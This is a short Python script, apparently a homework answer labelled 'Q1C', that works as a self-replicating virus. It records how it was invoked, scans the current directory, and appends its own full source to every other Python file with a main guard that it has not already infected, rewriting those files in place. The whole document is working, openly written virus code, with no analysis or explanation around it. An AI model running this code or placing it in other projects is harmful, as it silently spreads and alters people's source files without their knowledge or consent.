import os
import sys

current_directory = os.getcwd()
current_file = os.path.basename(__file__)
current_file_path = os.path.abspath(__file__)
output_file_path = os.path.join(current_directory, "Q1C.out")
invoking_command_parts = sys.argv
invoking_command = " ".join(invoking_command_parts)
current_read_file = ""

with open(current_file_path, 'r') as reading_current_file:
    current_read_file = reading_current_file.read()
    
with open(output_file_path, 'a') as output_file:
    output_file.write(invoking_command + '\n')
    
current_items_in_directory = os.listdir(current_directory)
current_items_in_directory.remove(str(current_file))
python_file_directory = []

for item in current_items_in_directory:
    if '.py' in item:
        python_file_directory.append(item)
    else:
        pass

for file in python_file_directory:
    with open(file, "r") as curr_f:
        content = curr_f.read()
        if "if __name__ == \"__main__\":" in content and "output_file_path = os.path.join(current_directory, \"Q1C.out\")" not in content:
            with open(file, 'w+') as infected_file:
                infected_file.write(content + '\n')
                infected_file.write(current_read_file)